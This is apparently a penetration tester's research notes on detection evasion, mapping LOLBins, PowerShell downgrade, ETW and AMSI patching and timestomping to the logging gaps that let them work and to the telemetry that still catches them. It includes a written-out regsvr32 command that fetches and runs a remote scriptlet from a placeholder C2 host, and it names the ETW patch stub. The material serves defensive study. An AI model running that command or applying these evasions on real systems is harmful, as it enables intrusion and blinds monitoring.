# Evasion research is telemetry mapping: every technique that works works because a sensor does not exist where it runs

Detection evasion has a reputation as a cat-and-mouse game of tricks, and the reputation is wrong in a way that matters. Every evasion that actually works, works for a structural reason: the telemetry that would catch the behavior is not collected, not forwarded, not parsed, or costs too much to alert on. That makes evasion research fundamentally a mapping exercise -- for each technique, identify which sensor should see it, determine why that sensor does not, and then ask the second-order question: is this a gap an adversary found, or a gap your own architecture built? This repo holds the research notes from running that mapping against real estates, because the blind spots I care about are the ones your logging design manufactured.

## LOLBins are not a trick -- they are a trust-budget exploit

Living-off-the-land binaries work for one reason: the process is pre-trusted by every allowlist, EDR exclusion, and analyst assumption in the environment. `rundll32.exe`, `mshta.exe`, `regsvr32.exe`, `certutil.exe`, `msxsl.exe` -- these carry valid signatures, appear in every baseline, and frequently sit in exclusion lists built years ago for compatibility. The mechanics of the classic Squiblydoo pattern are worth stating exactly, because the detection story lives in the details:

```
regsvr32.exe /s /u /i:http://c2.example/payload.sct scrobj.dll
# mechanism: regsvr32 with /i loads the URL as an SCT scriptlet via
# the ScriptComponentHost; no file lands on disk by default;
# the script body executes under a trusted signed binary
```

The second-order meaning is that the detection surface is almost entirely structural, not signature-based: a signed Windows binary spawning from an Office application, or making an outbound HTTP fetch, is the behavior -- and Sysmon Event ID 1 (process create, parent-child plus command line) and Event ID 3 (network connect, with the initiating process image) see both regardless of which LOLBin is used. The reason LOLBins keep working in environments that own these events is that the events are collected but the parent-child and network-context analytics are never built. That is not an adversary outsmarting you; that is a detection backlog wearing an attacker's costume.

## The logging gaps your architecture manufactured

The blind spots worth mapping are the ones you built. Four recur in nearly every estate I assess. First, Windows Event Log channel-size defaults: `Security.evtx` at 20 MB on busy domain controllers rolls in minutes, and any detection that depends on looking back is bounded by a registry value (`HKLM\SYSTEM\CurrentControlSet\Services\EventLog\Security\MaxSize`) nobody has reviewed since build day. Second, PowerShell visibility: Module Logging (Event 4103), Script Block Logging (4104), and Transcription are separate policies under `HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\` -- and estates routinely enable scriptblock only, losing the module-level telemetry that catches downgraded hosts. Third, the downgrade itself: `powershell.exe -version 2` drops the host to a runtime without modern logging unless v2 is removed (`Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2`), which is a five-minute hardening step that defeats an entire evasion class. Fourth, ETW-based agents: an attacker who patches the `EtwEventWrite` sequence in a process (the classic `xor eax, eax; ret` stub) blinds in-process ETW telemetry while the process keeps running normally -- visible only if you compare reported state to external observation.

```
# verify your own visibility before researching the adversary's
Get-WinEvent -ListLog Microsoft-Windows-PowerShell/Operational |
  Select-Object LogName, IsEnabled, MaximumSizeInBytes
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=10} -MaxEvents 5
# if that second command errors or returns nothing, your evasion
# research begins at home: no EID 10 means no process-access telemetry at all
```

A field note that captures the pattern: on an engagement against a well-funded client, we requested a Sysmon event sample as a precondition and found the configuration file present on disk but the service set to Manual and stopped on roughly a third of the estate -- a deployment tool had rolled it back after an OS reimage and nobody reconciled state. The attackers in their threat model did not need to evade Sysmon; the patch process already had.

## What remains observable when the technique succeeds

The discipline in this research is to end every technique note with the honest question: if this evasion works completely, what still leaked? The answer is rarely nothing, and the leftovers are where detection engineering lives:

| Technique | Primary sensor defeated | Structural reason | What still leaks |
|---|---|---|---|
| LOLBin execution | signature-based AV | trusted signed binary | parent-child + network in Sysmon 1/3 |
| Scriptblock downgrade | PS 4104 logging | v2 runtime lacks modern logging | 4688 command line with `-version 2` flag |
| ETW patch in-process | EDR in-proc telemetry | self-modifying code in trusted process | Sysmon EID 8 CreateRemoteThread, module-load anomalies |
| AMSI patch | script content inspection | in-memory patch of AmsiScanBuffer | 4104 still logs blocks on some hosts; host-state deltas |
| Timestomping | file timeline analysis | MACE attribute rewrite | `$UsnJrnl:$J` records the attribute change |
| Deleted-then-replaced files | file-create alerts | artifact short-lived | USN journal, Volume Shadow copies, EDR ring buffers |

The USN journal row deserves emphasis because it is the cheapest control in the table: everything on NTFS volume writes through the change journal (`C:\$Extend\$UsnJrnl:$J`), and timestomping, rapid create-delete staging, and in-place file replacement all leave journal records that survive the file's deletion. An analytic that watches the journal catches several of the above rows with one data source that costs almost nothing to collect.

## The cost curve of evasion, and what it buys the defender

Every evasion has a price in development time, fragility, and noise, and the price curve is the strategic signal. Blocking a known dumper binary costs the adversary minutes to route around; building detection that watches the LSASS access right (`GrantedAccess 0x1010`) regardless of caller costs the adversary a genuine development investment, because the only bypass is to avoid the API path entirely -- which constrains what their tool can do. The same curve explains why commodity loaders rotate monthly while structural detections age slowly: a rule that watches a behavior survives the adversary's recompile, and a rule that watches a hash dies with the build. Read your own alert queue with that lens -- every alert keyed to a name, a hash, or a specific compile artifact is an investment the adversary amortizes to zero on their next build, and every alert keyed to a structural invariant is one they must design around, at real cost, every time.

The remediation economics follow the same shape as the technique table: remove PowerShell v2 (trivial, kills a class), raise event-log sizes (trivial, extends lookback), deploy Sysmon with a curated config (a project, unlocks the structural analytics), build parent-child and handle-access analytics (the actual detection engineering). Order the work by cost-per-class-defeated, not by sophistication -- the five-minute registry change that removes PowerShell v2 defeats more real intrusions than a quarter of detection engineering spent on obfuscated script analytics, because the downgrade path is what commodity tooling reaches for first and the sophisticated adversary is not the one who trips your best rule anyway. The second-order meaning for defenders: invest where the evasion price goes up. A control the adversary bypasses in five minutes was never a control; it was a speed bump with a license cost.

## How this research is consumed by both sides

For the red team, these notes are technique selection and constraint documentation: knowing which sensor you are about to defeat and at what cost is what turns opportunistic hacking into an operation with an OPSEC budget. For the blue team, the notes are a blind-spot inventory with named owners -- each structural reason in the table above is a ticket: collect the event, build the analytic, or document the accepted risk. The honest version of the relationship is that both sides are mapping the same terrain from opposite ends, and the terrain is your telemetry architecture, not their tooling. When an environment's coverage improves, the techniques do not stop working -- they get more expensive, and expense is the only thing that reliably changes adversary behavior.

Evasion is not the art of hiding -- it is the science of finding the line where your visibility ends, and every line you find is a decision someone in your organization made without knowing it was a security decision.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
